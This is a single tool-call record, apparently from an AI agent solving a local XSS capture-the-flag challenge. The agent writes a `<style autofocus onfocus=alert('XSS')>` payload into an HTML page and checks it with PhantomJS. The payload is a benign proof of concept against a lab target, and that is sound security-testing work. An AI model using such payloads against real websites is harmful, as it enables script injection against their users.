# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1,124","command":"docker exec 26ed920150e0 sh -c 'cat \u003e /tmp/gen2.py \u003c\u003c\"PY\"\nimport sys\nsys.path.insert(0,\"/python-docker\")\nfrom constants import XSS_CONTENT_TAG\nq = chr(39)\nv = \"\u003cstyle autofocus onfocus=alert(\" + q + \"XSS\" + q + \")\u003e\"\nopen(\"/python-docker/static/t3.html\",\"w\").write(XSS_CONTENT_TAG.format(\"23\",\"Star\",v,\"\",\"\"))\nprint(\"written:\", v)\nPY\ncd /python-docker \u0026\u0026 python /tmp/gen2.py \u0026\u0026 export QT_QPA_PLATFORM=phantom \u0026\u0026 printf \"http://localhost:5000/static/t3.html\\n\" | timeout 15 phantomjs check.js | head -3; echo EXIT=$?' 2\u003e\u00261 | tail -12","timeout":40},"identifier":"verify_payload_first_line"}
```

